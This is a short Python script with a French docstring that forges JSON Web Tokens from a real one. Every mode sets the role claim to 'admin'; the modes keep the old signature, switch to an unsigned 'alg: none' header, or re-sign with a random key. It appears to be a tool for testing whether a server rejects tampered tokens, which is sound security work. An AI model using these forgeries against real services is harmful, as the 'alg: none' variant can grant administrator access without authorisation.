#!/usr/bin/env python3
"""Fabrique un jeton modifié à partir d'un vrai : python3 scripts/forger-jeton.py <role|none|autre-cle> <jeton>."""
import sys, json, base64, hmac, hashlib, secrets
def b64(d): return base64.urlsafe_b64encode(d).rstrip(b"=").decode()
def unb64(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
mode, token = sys.argv[1], sys.argv[2]
h, c, sig = token.split(".")
claims = json.loads(unb64(c))
claims["role"] = "admin"
if mode == "role":
    claims["role"] = "admin"
    print(f"{h}.{b64(json.dumps(claims, separators=(',', ':')).encode())}.{sig}")
elif mode == "none":
    header = b64(json.dumps({"alg": "none", "typ": "JWT"}, separators=(',', ':')).encode())
    print(f"{header}.{b64(json.dumps(claims, separators=(',', ':')).encode())}.")
elif mode == "autre-cle":
    header = b64(json.dumps({"typ": "JWT", "alg": "HS256"}, separators=(',', ':')).encode())
    body = b64(json.dumps(claims, separators=(',', ':')).encode())
    key = secrets.token_hex(32).encode()
    sig = b64(hmac.new(key, f"{header}.{body}".encode(), hashlib.sha256).digest())
    print(f"{header}.{body}.{sig}")
